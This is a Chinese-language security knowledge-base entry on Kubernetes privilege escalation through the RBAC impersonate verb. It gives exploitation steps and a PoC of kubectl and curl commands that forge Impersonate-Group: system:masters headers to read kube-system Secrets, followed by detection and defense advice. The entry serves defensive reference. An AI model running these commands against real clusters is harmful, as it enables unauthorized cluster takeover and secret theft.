---
id: cloud-k8s-rbac-impersonate-user-group-cluster-admin
title: RBAC impersonate 权限滥用：伪造 Impersonate-User/Impersonate-Group 头冒充 system:masters 接管集群
type: scenario
domain: cloud
path: cloud/k8s
technique: k8s-rbac-impersonate-user-group-privesc
aliases:
- K8s impersonate 提权
- Impersonate-User
- Impersonate-Group
- kubectl --as
- --as-group system:masters
- Kubernetes 身份模拟
tags:
- kubernetes
- rbac
- impersonation
- privilege-escalation
- system-masters
- cluster-admin
severity: high
confidence: high
status: verified
cve: []
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V819
  verified_at: '2026-11-15T14:05:58+08:00'
  notes: '已对照原文核对：ClusterRole users/groups impersonate、ClusterRoleBinding 绑定 SA、curl 构造 Impersonate-Group: system:masters + Impersonate-User: null、kubectl --as/--as-group 均与原文一致；dedup top 候选为 create clusterrolebindings 绑定提权与 CA 伪造证书，机制不同非重复。未验证点：未在真实集群复跑。'
---

## 一句话结论

当某个身份被授予对 `users`/`groups` 的 `impersonate` verb 时，攻击者可以在请求中伪造 `Impersonate-User`、`Impersonate-Group` 等头部（或使用 `kubectl --as`/`--as-group`），让 apiserver 把请求身份替换为任意用户或组；冒充内置的 `system:masters` 组即可获得 cluster-admin 权限，直接接管集群。

## 原理

- Kubernetes 的模拟（impersonation）本是给管理员调试授权策略用的合法功能。认证过滤器在完成原始请求认证后，若发现 `Impersonate-*` 头，会先检查原始身份是否拥有对应资源的 `impersonate` 权限：`Impersonate-User` 需要 `users` 的 impersonate，`Impersonate-Group` 需要 `groups` 的 impersonate（并且必须先声明 Impersonate-User）。
- 检查通过后，apiserver 把本次请求的 UserInfo（用户名、组、extra、uid）整体替换为头部声明的身份，后续授权（RBAC）针对的是“被模拟的身份”，而不是原始身份。
- 因此 `impersonate` 不是普通读权限，而是完整的身份切换原语：拿到它等于能变成任意用户/组。
- 默认集群存在 ClusterRoleBinding，把 `cluster-admin` 授予组 `system:masters`；只要冒充该组，所有授权检查都会按集群管理员放行。
- 可用的请求头包括 `Impersonate-User`、`Impersonate-Group`（可重复设置多个组）、`Impersonate-Uid`、`Impersonate-Extra-<name>`。

## 触发条件

- 当前身份（用户或 ServiceAccount）在某个 Role/ClusterRole 中被授予 `impersonate` verb，典型规则是 `apiGroups: [""]`、`resources: ["users", "groups"]`、`verbs: ["impersonate"]`，或 resources 为 `*`。
- 该 Role 通过 RoleBinding/ClusterRoleBinding 绑定到当前身份。
- apiserver 可达且凭据有效。
- 目标用户/组（如 `system:masters`、高权限 SA 对应身份）确实拥有更高权限。

## 利用步骤

1. 枚举权限，确认存在 `impersonate`：`kubectl auth can-i impersonate users`、`kubectl auth can-i --list`，或调用 SelfSubjectRulesReview 查看 rules。
2. 用 `kubectl --as <user>` 先验证身份替换是否生效（如 `kubectl --as system:admin auth whoami`）。
3. 冒充组 `system:masters`：`kubectl --as system:admin --as-group system:masters get secrets -n kube-system`。
4. 也可以直接冒充高权限 ServiceAccount：`kubectl --as system:serviceaccount:<ns>:<sa> ...`（需要 users 的 impersonate 权限）。
5. 拿到管理员能力后读取 Secret、创建特权 Pod 或创建持久化后门，完成接管。

## PoC

```bash
# 确认 impersonate 权限
kubectl auth can-i impersonate users
kubectl auth can-i impersonate groups

# kubectl 方式：冒充 system:masters 组读取 kube-system Secret
kubectl --as system:admin --as-group system:masters get secrets -n kube-system

# curl 方式：直接构造模拟头（TOKEN 为攻击者自己的低权凭据）
curl -k -H "Authorization: Bearer $TOKEN" \
  -H "Impersonate-User: null" \
  -H "Impersonate-Group: system:masters" \
  -H "Accept: application/json" \
  https://<master>:6443/api/v1/namespaces/kube-system/secrets/
```

`Impersonate-User` 的取值可以是任意用户名（示例用 `null`），关键在 `Impersonate-Group: system:masters` 对应 cluster-admin 的默认绑定。

## 变体与关联

- 授权规则变体：只给 `users` 的 impersonate 时可以冒充具体高权限 SA（`system:serviceaccount:<ns>:<sa>`）；给 `groups` 的 impersonate 时可以加入任意组，`system:masters` 最直接。
- `Impersonate-Extra-*` 可伪造额外属性，配合把权限绑定到 extra 字段的 RBAC 规则可绕过基于 extra 的授权。
- 与 `bind`/`escalate` 的区别：`bind` 是创建绑定把自己没权限的角色绑给已有身份，`escalate` 是修改角色扩大权限；`impersonate` 是直接替换请求身份，无需修改任何 RBAC 对象，隐蔽性更强。
- 关联：[[cloud-k8s-k8s-rbac-clusterrolebinding-privesc]]（创建绑定接管）、[[cloud-k8s-k8s-rbac-secret-read]]（取得管理员后的凭据窃取）、[[cloud-k8s-k8s-pod-sa-token-rbac-enumeration]]（前置权限枚举）。

## 检测与防御

- 检测：apiserver 审计日志中带 `impersonatedUser`/`impersonatedGroups` 字段的请求；原始身份与所冒充身份不一致；普通 SA/用户出现 `system:masters` 组的操作。
- 检测：对 `impersonate` verb 的授权变更与使用做告警；重点关注冒充 `system:masters`、`system:cluster-admins` 等内置高权限组的行为。
- 防御：不把 `impersonate` 授予业务 SA 或普通用户；如确需调试，限定到具体 `resourceNames`/低权用户并配套审计。
- 防御：定期审计 `kubectl auth can-i --list` 输出中的 impersonate；对 Role/ClusterRole 中的 `impersonate` verb 做准入扫描。
- 加固：监控滥用 `--as` 的自动化脚本；为管理员调试单独建低权限模拟账号，避免直接模拟 `system:masters`。
